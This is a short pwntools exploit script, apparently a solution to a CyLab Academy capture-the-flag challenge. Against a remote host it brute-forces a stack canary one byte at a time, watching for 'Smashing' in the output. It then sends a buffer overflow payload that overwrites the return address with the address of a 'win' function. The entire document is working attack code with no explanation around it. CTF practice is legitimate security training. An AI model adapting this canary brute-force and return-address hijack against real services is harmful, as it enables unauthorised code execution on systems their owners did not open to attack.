from pwn import *


context.log_level = 'critical'


host = 'chatelaine.cylabacademy.net' 
port = 22598                         
canary = b''                        
win_addr = 0x08049236                


for i in range(1, 5):                #calculating canary 
    for j in range(256):
        p = remote(host, port)

        p.sendlineafter(b'> ', str(64 + i).encode())
        p.sendlineafter(b'> ', b'A' * 64 + canary + bytes([j]))

        output = p.recvall()
        p.close()

        if b'Smashing' not in output:       
            canary += bytes([j])
            break

#payload
p = remote(host, port)

payload = b'A' * 64 + canary + b'B' * 16 + p32(win_addr)

p.sendlineafter(b'> ', b'200')
p.sendlineafter(b'> ', payload)

print(p.recvall().decode(errors='ignore'))
p.close()
